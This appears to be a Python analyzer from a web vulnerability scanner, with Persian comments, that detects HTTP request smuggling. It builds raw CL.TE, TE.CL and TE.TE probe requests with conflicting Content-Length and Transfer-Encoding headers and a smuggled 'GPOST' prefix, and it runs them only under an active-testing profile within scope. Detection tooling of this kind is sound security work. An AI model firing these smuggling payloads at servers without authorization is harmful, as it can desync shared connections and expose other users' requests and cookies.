"""
آنالایزر HTTP Request Smuggling (CWE-444) — فقط با تأیید صریح.

شرط اجرا: پروفایل اسکن اجازه‌ی تست فعال بدهد (lab-active).
برای خاموش‌کردن، در تنظیمات اسکن «request_smuggling»: false بگذارید.

روش (مانند Burp Scanner):
  برای هر پروب، یک اتصال خام به میزبان/پورت هدف باز می‌شود؛ درخواستی با هدرهای
  متناقض CL/TE و یک پیشوند قاچو (GPOST /shadowscan-smug-<token>) ارسال می‌شود و بلافاصله
  یک درخواست عادی GET روی همان اتصال می‌آید. اگر پاسخ دوم متعلق به پیشوند قاچو بود
  (توکن یا GPOST در آن دیده شد) یا درخواست دوم timeout شد در حالی که روی اتصال تازه
  عادی جواب می‌دهد → desync تأیید می‌شود.
حداکثر ۳ پروب × ۲ درخواست؛ هیچ داده‌ای تغییر نمی‌کند.
"""

from __future__ import annotations

import logging
import secrets

from analyzers.base import (
    BaseAnalyzer,
    Confidence,
    EvidenceResult,
    FindingResult,
    ScanContext,
    ScanPhase,
    Severity,
)
from core.finding_factory import make_finding
from core.probe_utils import active_allowed, profile_name
from core.raw_http import RawConnection
from core.scan_policy import ScopeViolation

logger = logging.getLogger("shadowscan.analyzers.request_smuggling")

SMUGGLE_PATH = "/shadowscan-smug-"
PROBES = ("CL.TE", "TE.CL", "TE.TE")


def build_probe(kind: str, host_header: str, token: str) -> bytes:
    path = f"{SMUGGLE_PATH}{token}"
    if kind == "CL.TE":
        raw = (
            f"POST / HTTP/1.1\r\nHost: {host_header}\r\nContent-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nX"
        )
    elif kind == "TE.CL":
        smuggled = f"GPOST {path} HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1"
        chunk = f"{len(smuggled):x}\r\n{smuggled}\r\n0\r\n\r\n"
        raw = (
            f"POST / HTTP/1.1\r\nHost: {host_header}\r\nContent-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n{chunk}"
        )
    else:
        raw = (
            f"POST / HTTP/1.1\r\nHost: {host_header}\r\nContent-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 6\r\nTransfer-Encoding: xchunked\r\nTransfer-Encoding : chunked\r\n\r\n0\r\n\r\nX"
        )
    return raw.encode("latin-1")


def follow_up(host_header: str, token: str) -> bytes:
    return f"GET /?shsmug={token} HTTP/1.1\r\nHost: {host_header}\r\n\r\n".encode("latin-1")


class RequestSmugglingAnalyzer(BaseAnalyzer):
    name = "request_smuggling"
    description = "HTTP Request Smuggling با پروب‌های CL.TE / TE.CL / TE.TE (فقط با تأیید صریح، CWE-444)"
    phase = ScanPhase.VULN_TESTING
    category = "request_smuggling"

    async def should_run(self, context: ScanContext) -> bool:
        return bool(self.enabled)

    async def analyze(self, target_url, context, session) -> list[FindingResult]:
        config = getattr(session, "scan_config", None) or {}
        if not active_allowed(session):
            logger.info("request_smuggling: پروفایل «%s» اجازه تست فعال ندارد.", profile_name(session))
            return []
        if config.get("request_smuggling") is False:
            logger.info("request_smuggling: با تنظیم صریح غیرفعال شد.")
            return []

        scope = getattr(session, "scope", None)
        if scope is None:
            return []
        host, port, tls = scope.host, scope.port, scope.scheme == "https"
        host_header = f"{host}:{port}" if port not in (80, 443) else host
        token = secrets.token_hex(5)

        # پایه: اتصال تازه باید پاسخ عادی بدهد
        baseline = self._exchange(host, port, tls, host_header, follow_up(host_header, "base"), scope=scope)
        if baseline is None or baseline[1] is None or baseline[1].status >= 500:
            logger.info("request_smuggling: اتصال خام به هدف برقرار نشد؛ بررسی انجام نشد.")
            return []

        findings: list[FindingResult] = []
        for kind in PROBES:
            conn = RawConnection(host, port, tls, scope=scope)
            try:
                conn.connect()
                conn.send(build_probe(kind, host_header, token))
                first = conn.read_response()
                conn.send(follow_up(host_header, token))
                second = conn.read_response(timeout=6.0)
            except ScopeViolation:
                raise
            except Exception as exc:
                logger.debug("request_smuggling %s: %s", kind, exc)
                continue
            finally:
                conn.close()

            if second is None:
                if first is not None and first.status == 400:
                    continue  # سرور درخواست متناقض را صریحاً رد کرد و اتصال را بست → امن است
                findings.append(self._finding(target_url, kind, Severity.HIGH, Confidence.TENTATIVE,
                                              f"پروب {kind}: درخواست بعدی روی همان اتصال timeout شد در حالی که روی اتصال تازه پاسخ عادی (HTTP {baseline[1].status}) می‌آید؛ نشانه‌ی CL.TE desync."))
                continue
            if token in second.raw or "GPOST" in second.raw or SMUGGLE_PATH in second.raw:
                findings.append(self._finding(target_url, kind, Severity.CRITICAL, Confidence.CERTAIN,
                                              f"پروب {kind}: پاسخ درخواست بعدی متعلق به پیشوند قاچوشده بود (HTTP {second.status}) — سرور هدرهای CL/TE را ناسازگار تفسیر می‌کند.",
                                              evidence=second.raw[:1200]))
                break

        return findings

    @staticmethod
    def _exchange(host, port, tls, host_header, raw, scope=None):
        conn = RawConnection(host, port, tls, scope=scope)
        try:
            conn.connect()
            conn.send(raw)
            return raw, conn.read_response()
        except ScopeViolation:
            raise
        except Exception:
            return None
        finally:
            conn.close()

    def _finding(self, target_url, kind, severity, confidence, observation, evidence="") -> FindingResult:
        return make_finding(
            title=f"HTTP Request Smuggling ({kind})",
            category="request_smuggling",
            location=target_url,
            target=target_url,
            description=(observation + " مهاجم می‌تواند درخواست‌های دیگر کاربران را پیشوندگذاری/دزدید (صف response queue poisoning) و به کوکی‌ها یا احراز هویت آن‌ها دسترسی پیدا کند."),
            cwe_id="CWE-444",
            severity=severity,
            confidence=confidence,
            http_method="POST",
            evidence_summary=observation[:200],
            include_poc=False,
            evidence=[EvidenceResult(ev_type="raw", title="مشاهده", raw_data=(evidence or observation)[:1200], extra_data={"probe": kind})],
        )
